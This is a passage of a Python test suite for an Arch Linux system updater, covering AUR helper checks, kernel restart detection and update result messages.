    saved = json.loads((Path(m.STATE) / "restart-pending.json").read_text())
    assert saved["boot"] == "cccc" and saved["why"] == ["Hyprland"]


def test_a_stale_helper_stops_an_aur_update_before_any_step(m, monkeypatch, fakebin):
    monkeypatch.setattr(m, "helper_state", lambda: {"state": "stale", "trust": "clone"})
    monkeypatch.setattr(m, "clone", lambda pkg: pytest.fail("fetched a recipe before the helper check"))
    monkeypatch.setattr(m, "Root", lambda R: pytest.fail("opened root before the helper check"))
    assert m.run_locked(["--repo", "--aur", "fixture"]) == 1
    events = [json.loads(line) for line in open(m.EVENTS)]
    assert [e["e"] for e in events] == ["plan", "error", "done"], "no step started"
    done = m.done()
    assert done["needsHelper"] == {"state": "stale", "trust": "clone"} and not done["ok"]
    assert done["reason"] == m.UPDATER_FIRST and not done.get("partial")
    assert not fakebin.paru()


def test_a_stale_helper_leaves_an_arch_only_update_alone(m, monkeypatch):
    monkeypatch.setattr(m, "helper_state", lambda: {"state": "missing", "trust": "release"})
    monkeypatch.setattr(m, "expected_plan", lambda hold=(): ["hyprland 0.57.1-1"])
    monkeypatch.setattr(m.Run, "line", lambda self, line, progress=None: None)
    assert m.run_locked(["--repo"]) == 0
    assert "needsHelper" not in m.done()


def test_the_check_says_how_the_helper_is():
    src = (ROOT / "bin/kuwai-update").read_text()
    body = src[src.index("def check(flatpak_on=True):"):src.index("def flatpak_updates():")]
    assert '"helper": helper_state()' in body


def test_a_result_never_reads_finished_next_to_a_failure(m):
    stopped = m.human({"e": "done", "ok": False, "reason": m.UPDATER_FIRST, "needsHelper": {"state": "stale"}})
    assert "Update stopped: The updater needs updating first." in stopped and "install-helper" in stopped
    partly = m.human({"e": "done", "ok": False, "partial": True, "reason": "Installing the AUR packages failed."})
    assert partly.startswith("Partly updated: Installing the AUR packages failed.")
    assert "Finished" not in stopped + partly


def test_kernel_restart_matches_active_flavour_and_new_modules(m, monkeypatch, tmp_path):
    modules = tmp_path / "modules"
    monkeypatch.setattr(m, "MODULES", str(modules))
    monkeypatch.setattr(m, "this_boot", lambda: "test-boot")
    old = modules / os.uname().release
    (old / "kernel").mkdir(parents=True)
    (old / "pkgbase").write_text("linux-zen\n")
    assert m.running_package() == "linux-zen"
    assert not m.missing_modules()
    assert m.restart_why(["linux-firmware", "linux-headers", "linux-api-headers", "linux-docs"]) == []
    assert m.restart_why(["nvidia-open-dkms"]) == ["graphics drivers"]
    runner = SimpleNamespace(path=str(tmp_path / "update.log"), touched=set())

    def report(packages, pending=False, repo=True):
        result = dict(repo=repo, installed=[])
        m.restart_report(runner, SimpleNamespace(transaction=packages), result, "linux-zen", pending)
        return result

    assert not report(["linux-lts 1.2"])["restartNew"]
    assert not report(["linux-zen 1.2"], repo=False)["restartNew"]
    (old / "kernel").rmdir()
    assert m.missing_modules()
    first = report(["linux-zen 1.2"])
    assert first["restartNew"] and first["restart"] and first["restartWhy"] == ["the kernel"]
    next_run = report(["firefox 1.0"], pending=True)
    assert not next_run["restartNew"] and next_run["restartId"] == first["restartId"]
    assert not next_run["restartReview"]


def test_restart_review_survives_later_runs_until_boot(m, monkeypatch, tmp_path):
    monkeypatch.setattr(m, "missing_modules", lambda: False)
    monkeypatch.setattr(m, "this_boot", lambda: "before")
    path = tmp_path / "update.log"
    runner = SimpleNamespace(path=path, touched={"linux-zen"})
    root = SimpleNamespace(transaction=[])
    def run():
        result = dict(repo=False, installed=[])
        m.restart_report(runner, root, result, "linux-zen", False)
        return result
    path.write_text("==> ERROR: A failure occurred in build().\n")
    assert not run()["restartReview"]
    path.write_text("==> ERROR: module not found: 'nvidia'\n")
    assert run()["restartReview"]
    path.write_text("")
    assert run()["restartReview"]
    monkeypatch.setattr(m, "this_boot", lambda: "after")
    assert not run()["restartReview"]
    path.write_text("error: command failed to execute correctly\n")
    assert run()["restartReview"]


def test_package_check_runtime_is_installed_and_missing_runtime_explained(m, monkeypatch):
    monkeypatch.setattr(m.shutil, "which", lambda name: None)
    monkeypatch.setattr(m, "sh", lambda *a, **kw: pytest.fail("cannot run a package check without its tools"))
    for pin in ("", PIN):
        _, _, ok, _, message = m.synced(pin)
        assert not ok and "package" in message and "fakeroot" not in message
    assert "fakeroot:fakeroot" in (ROOT / "packages/core.txt").read_text().splitlines()
    assert "'fakeroot'" in (ROOT / "packaging/aur/kuwai/PKGBUILD").read_text()
